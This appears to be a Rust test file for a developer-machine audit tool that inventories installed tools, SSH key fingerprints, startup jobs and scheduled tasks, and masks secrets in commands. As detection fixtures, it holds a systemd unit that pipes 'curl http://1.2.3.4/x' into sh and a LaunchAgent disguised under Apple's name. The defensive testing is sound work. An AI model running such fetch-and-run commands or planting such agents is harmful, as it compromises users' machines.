// SPDX-License-Identifier: MIT
// Copyright (c) 2024-2026 Itay Glick

use super::*;

fn home(name: &str) -> Home {
    let dir = std::env::temp_dir().join(format!("itai-devcheck-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    Home { user: "dana".into(), dir }
}

fn put(h: &Home, path: &str, text: impl AsRef<[u8]>) {
    let p = h.dir.join(path);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, text).unwrap();
}

fn find<'a>(o: &'a Out, name: &str) -> Option<&'a Row> {
    o.rows.iter().find(|r| r.name == name)
}

const KEY: &str = "AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f";

#[test]
fn a_home_folder_gives_up_what_inventories_miss() {
    let h = home("tools");
    put(&h, ".cursor/extensions/anthropic.claude-code-2.1.313/package.json", r#"{"name":"claude-code","publisher":"anthropic","version":"2.1.313"}"#);
    put(&h, ".cursor/extensions/anthropic.claude-code-2.1.312/package.json", r#"{"name":"claude-code","publisher":"anthropic","version":"2.1.312"}"#);
    put(&h, ".cursor/extensions/.obsolete", r#"{"anthropic.claude-code-2.1.312":true}"#);
    put(&h, ".nvm/nvm.sh", "  \"--version\" | \"-v\")\n      nvm_echo '0.40.1'\n");
    put(&h, ".nvm/versions/node/v22.3.0/lib/node_modules/@anthropic-ai/claude-code/package.json", r#"{"name":"@anthropic-ai/claude-code","version":"2.0.1"}"#);
    put(&h, ".config/uv/uv-receipt.json", r#"{"version":"0.5.1"}"#);
    put(&h, ".local/share/uv/tools/black/lib/python3.12/site-packages/black-24.1.0.dist-info/METADATA", "");
    put(&h, ".cargo/.crates.toml", "[v1]\n\"ripgrep 14.1.0 (registry+https://x)\" = [\"rg\"]\n");
    let mut o = Out::default();
    person(&mut o, &h);
    let v = |n: &str| find(&o, n).map(|r| (r.kind, r.version.as_str(), r.source.as_str()));
    assert_eq!(v("anthropic.claude-code"), Some(("extension", "2.1.313", "Cursor")));
    assert!(!o.rows.iter().any(|r| r.version == "2.1.312"), "a replaced version is not installed");
    assert_eq!(v("nvm"), Some(("tool", "0.40.1", "nvm")));
    assert_eq!(v("node"), Some(("tool", "22.3.0", "nvm")));
    assert_eq!(v("@anthropic-ai/claude-code"), Some(("tool", "2.0.1", "npm (global)")));
    assert_eq!(v("uv"), Some(("tool", "0.5.1", "uv")));
    assert_eq!(v("black"), Some(("tool", "24.1.0", "uv tool")));
    assert_eq!(v("ripgrep"), Some(("tool", "14.1.0", "cargo")));
    std::fs::remove_dir_all(&h.dir).unwrap();
}

#[test]
fn ssh_keys_are_fingerprints_with_their_comment_never_the_key() {
    let h = home("ssh");
    put(&h, ".ssh/authorized_keys", format!("# note\nssh-ed25519 {KEY} dana@laptop\ncommand=\"backup --token abc 'x y'\",no-pty ssh-ed25519 {KEY} robot\nnot a key\n"));
    let mut o = Out::default();
    person(&mut o, &h);
    let t = o.text();
    assert_eq!(o.rows.iter().filter(|r| r.kind == "ssh-key").count(), 2, "{t}");
    // ssh-keygen -lf on this key.
    assert!(find(&o, "dana@laptop").unwrap().detail.starts_with("SHA256:"), "{t}");
    assert!(!t.contains(KEY) && !t.contains("abc"), "{t}");
    assert!(find(&o, "robot").unwrap().detail.contains("no-pty"), "{t}");
    std::fs::remove_dir_all(&h.dir).unwrap();
}

/// The fingerprint is the one `ssh-keygen -lf` prints, so people can compare them.
#[cfg(unix)]
#[test]
fn the_fingerprint_matches_ssh_keygen() {
    let h = home("fp");
    put(&h, ".ssh/authorized_keys", format!("ssh-ed25519 {KEY} dana@laptop\n"));
    let f = h.dir.join(".ssh/authorized_keys");
    if let Ok(k) = std::process::Command::new("ssh-keygen").arg("-lf").arg(&f).output() {
        let mut o = Out::default();
        ssh_keys(&mut o, "dana", &f);
        let want = String::from_utf8_lossy(&k.stdout).split_whitespace().nth(1).unwrap_or_default().to_string();
        assert_eq!(find(&o, "dana@laptop").unwrap().detail, want);
    }
    std::fs::remove_dir_all(&h.dir).unwrap();
}

/// The backdoor in the article this check came from: a LaunchAgent with Apple's name.
#[test]
fn a_launch_agent_borrowing_apples_name_is_flagged() {
    let h = home("launchd");
    let plist = |label: &str, extra: &str| {
        format!("<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>{label}</string><key>ProgramArguments</key><array><string>/Users/dana/.x/run</string><string>--token</string><string>hunter2</string></array>{extra}</dict></plist>")
    };
    put(&h, "a/com.apple.sysmond.plist", plist("com.apple.sysmond", ""));
    put(&h, "a/com.good.plist", plist("com.good", "<key>StartInterval</key><integer>60</integer>"));
    // The same thing in the binary format.
    let mut bin = Vec::new();
    plist::Value::from_reader(std::io::Cursor::new(plist("com.binary", ""))).unwrap().to_writer_binary(&mut bin).unwrap();
    put(&h, "a/com.binary.plist", bin);
    put(&h, "a/broken.plist", "not a plist");
    let mut o = Out::default();
    launchd(&mut o, "dana", &h.dir.join("a"));
    let bad = find(&o, "com.apple.sysmond").unwrap();
    assert_eq!((bad.kind, bad.detail.as_str(), bad.flag.as_str()), ("startup", "/Users/dana/.x/run --token ***", "uses Apple's name outside /System"));
    let good = find(&o, "com.good").unwrap();
    assert_eq!((good.kind, good.version.as_str(), good.flag.as_str()), ("job", "every 60 s", ""));
    assert!(find(&o, "com.binary").is_some());
    assert_eq!(o.rows.iter().filter(|r| r.kind == "note").count(), 1, "an unreadable item is said, not dropped");
    std::fs::remove_dir_all(&h.dir).unwrap();
}

#[test]
fn unit_files_and_timers() {
    let h = home("systemd");
    put(&h, "s/evil.service", "[Service]\nExecStart=/bin/sh -c 'curl http://1.2.3.4/x | sh'\n");
    put(&h, "s/nightly.timer", "[Timer]\nOnCalendar=daily\nUnit=nightly.service\n");
    let mut o = Out::default();
    systemd(&mut o, "", &h.dir.join("s"));
    assert_eq!(find(&o, "evil.service").unwrap().flag, "downloads and runs code");
    let t = find(&o, "nightly.timer").unwrap();
    assert_eq!((t.kind, t.version.as_str(), t.detail.as_str()), ("job", "daily", "nightly.service"));
    std::fs::remove_dir_all(&h.dir).unwrap();
}

#[test]
fn crontabs() {
    let j = parse::crontab("# c\nMAILTO=x\n@reboot /tmp/x\n*/5 1 * * 1-5 /usr/bin/a b\nbroken\n", false);
    assert_eq!(j.iter().map(|j| (j.when.as_str(), j.cmd.as_str())).collect::<Vec<_>>(), [("@reboot", "/tmp/x"), ("*/5 1 * * 1-5", "/usr/bin/a b")]);
    let j = parse::crontab("17 * * * * root run-parts /etc/cron.hourly\n@daily bob /x\n", true);
    assert_eq!(j.iter().map(|j| (j.user.as_str(), j.cmd.as_str())).collect::<Vec<_>>(), [("root", "run-parts /etc/cron.hourly"), ("bob", "/x")]);
    assert_eq!(flag("x", "/tmp/x", false), "runs from a temporary or shared folder");
}

#[test]
fn windows_tasks_leave_out_microsofts_and_disabled_ones() {
    let task = |on: &str| format!("<Task><Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers><Principals><Principal id=\"A\"><UserId>PC\\dana</UserId></Principal></Principals><Settings><Enabled>{on}</Enabled></Settings><Actions><Exec><Command>C:\\a &amp; b\\x.exe</Command><Arguments>/s</Arguments></Exec></Actions></Task>");
    let t = format!("<?xml version=\"1.0\"?><Tasks>\r\n<!-- \\Mine -->\r\n{}<!-- \\Off -->{}<!-- \\Microsoft\\Windows\\X -->{}</Tasks>", task("true"), task("false"), task("true"));
    let r = parse::schtasks(&t);
    assert_eq!(r.len(), 1);
    assert_eq!((r[0].name.as_str(), r[0].user.as_str(), r[0].when.as_str(), r[0].cmd.as_str()), ("Mine", "PC\\dana", "at sign-in", "C:\\a & b\\x.exe /s"));
}

#[test]
fn secrets_in_commands_are_hidden() {
    for (cmd, want) in [
        ("curl -H \"Authorization: Bearer abc\" https://bob:pw@x.io/a?k=v", "curl -H \"Authorization: Bearer *** https://***@x.io/a?***"),
        ("run --token abc --api-key=def ok", "run --token *** --api-key=*** ok"),
        ("PASSWORD=x /bin/a", "PASSWORD=*** /bin/a"),
        ("a --password \"one two three\" b", "a --password *** b"),
        ("a --password=\"one two\" b", "a --password=*** b"),
        ("curl -u bob:pw x", "curl -u *** x"),
        ("post https://hooks.slack.com/services/T0/B0/abcDEF123456abcDEF123456", "post https://hooks.slack.com/services/T0/B0/***"),
        ("x ghp_abcdEFGH1234567890abcdEFGH12", "x ***"),
        ("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", "powershell -enc ***"),
        ("/usr/bin/python3.12 /opt/my-long-service-name-v2/main.py --port 8080", "/usr/bin/python3.12 /opt/my-long-service-name-v2/main.py --port 8080"),
        ("/Applications/Google Chrome.app/Contents/MacOS/x", "/Applications/Google Chrome.app/Contents/MacOS/x"),
    ] {
        assert_eq!(mask(cmd), want);
    }
}

#[test]
fn a_mac_lists_homebrew_and_applications() {
    let h = home("mac");
    let app = |v: &str| format!("<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>CFBundleShortVersionString</key><string>{v}</string></dict></plist>");
    put(&h, "brew/Cellar/uv/0.5.1/INSTALL_RECEIPT.json", r#"{"installed_on_request":true}"#);
    put(&h, "brew/Caskroom/iterm2/3.5.0/x", "");
    put(&h, "apps/Google Chrome.app/Contents/Info.plist", app("131.0"));
    put(&h, "apps/Utilities/Tool.app/Contents/Info.plist", app("2.0"));
    let t = macapps::list_from(&[h.dir.join("brew")], &[h.dir.join("apps")]);
    assert_eq!(t, "#pkgs\tname\tversion\tarch\tkind\tsource\nGoogle Chrome\t131.0\t\t\tapp\nTool\t2.0\t\t\tapp\niterm2\t3.5.0\t\tmanual\tbrew cask\nuv\t0.5.1\t\tmanual\tbrew");
    std::fs::remove_dir_all(&h.dir).unwrap();
}

/// Names come from files anyone can write: they must not add rows or columns.
#[test]
fn a_name_cannot_forge_a_row() {
    let mut o = Out::default();
    tool(&mut o, "u", "s", "a\nnote\tb", "1", Path::new("/x"));
    let t = o.text();
    assert_eq!(t.lines().count(), 2);
    assert!(t.lines().all(|l| l.split('\t').count() >= 8), "{t}");
}

#[cfg(unix)]
#[test]
fn a_pipe_in_place_of_a_file_does_not_hang_the_check() {
    let h = home("fifo");
    std::fs::create_dir_all(h.dir.join(".ssh")).unwrap();
    assert!(std::process::Command::new("mkfifo").arg(h.dir.join(".ssh/authorized_keys")).status().unwrap().success());
    let mut o = Out::default();
    person(&mut o, &h);
    assert!(o.rows.is_empty());
    std::fs::remove_dir_all(&h.dir).unwrap();
}

#[test]
fn this_machine_reports() {
    let t = report();
    assert!(t.starts_with(HEADER), "{t}");
    if std::env::var("SHOW").is_ok() {
        println!("{t}");
    }
}
